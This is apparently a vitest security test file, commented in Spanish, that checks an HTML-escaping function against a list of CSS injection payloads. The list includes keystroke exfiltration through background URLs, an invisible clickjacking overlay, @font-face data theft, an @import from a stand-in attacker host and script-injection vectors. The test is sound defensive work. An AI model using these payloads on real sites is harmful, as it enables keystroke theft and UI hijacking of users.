/**
 * Suite Adversarial: Inmunidad frente a Inyección de Estilos CSS y Exfiltración (FR-015 / US5).
 * 
 * Valida la neutralización de ataques de exfiltración de pulsaciones de teclas (keystroke logging),
 * secuestro de interfaz (UI redressing), directivas @font-face y manipulación de selectores.
 */
import { describe, test, expect } from "vitest";
import { JSDOM } from "jsdom";
import { escapeHtml } from "../../../frontend/src/lib/html";

export const CSS_INJECTION_PAYLOADS = [
  // Exfiltración y captura de pulsaciones via background url
  `<input style="background: url(/log?k=a)" onkeydown="this.style.background='url(/log?k='+event.key)">`,

  // UI Redressing / Clickjacking de capa invisible
  `<div style="position:fixed;top:0;left:0;width:100vw;height:100vh;opacity:0;z-index:9999"></div>`,

  // Exfiltración de datos mediante carga remota de tipografías @font-face
  `<style>@font-face {font-family:x;src:url(/steal?data=)} body{font-family:x}</style>`,

  // Confusión de analizador CSS mediante comentarios y scripts
  `<style><!--</style><script>alert(1)</script>`,

  // Directivas obsoletas o vectoriales con comportamientos dinámicos
  `<div style="width: expression(alert(1));"></div>`,
  `<div style="behavior: url(script.htc);"></div>`,
  `<style>@import url('https://attacker.test/malicious.css');</style>`,
  `<link rel="stylesheet" href="javascript:alert(1)">`,
];

describe("CSS Injection & Exfiltration Resistance (FR-015)", () => {
  CSS_INJECTION_PAYLOADS.forEach((payload, index) => {
    test(`neutraliza inyección CSS vector #${index + 1}: ${payload.slice(0, 45)}`, () => {
      const clean = escapeHtml(payload);

      // Verificación de sanitización estricta: los tags no se preservan crudos
      expect(clean).not.toContain("<style");
      expect(clean).not.toContain("<link");
      expect(clean).not.toContain("<input");
      expect(clean).not.toContain("<div");

      // Verificación en el DOM de que no se inyectan hojas de estilo ni overlays maliciosos
      const dom = new JSDOM(`<!DOCTYPE html><html><head></head><body><div id="target"></div></body></html>`);
      const target = dom.window.document.getElementById("target")!;
      target.innerHTML = clean;

      // Ningún elemento style o link insertado en el documento
      expect(dom.window.document.querySelectorAll("style").length).toBe(0);
      expect(dom.window.document.querySelectorAll("link").length).toBe(0);

      // Ningún elemento con posición fija o z-index abusivo en el DOM activo
      const fixedElements = target.querySelectorAll('[style*="position:fixed"]');
      expect(fixedElements.length).toBe(0);
    });
  });
});
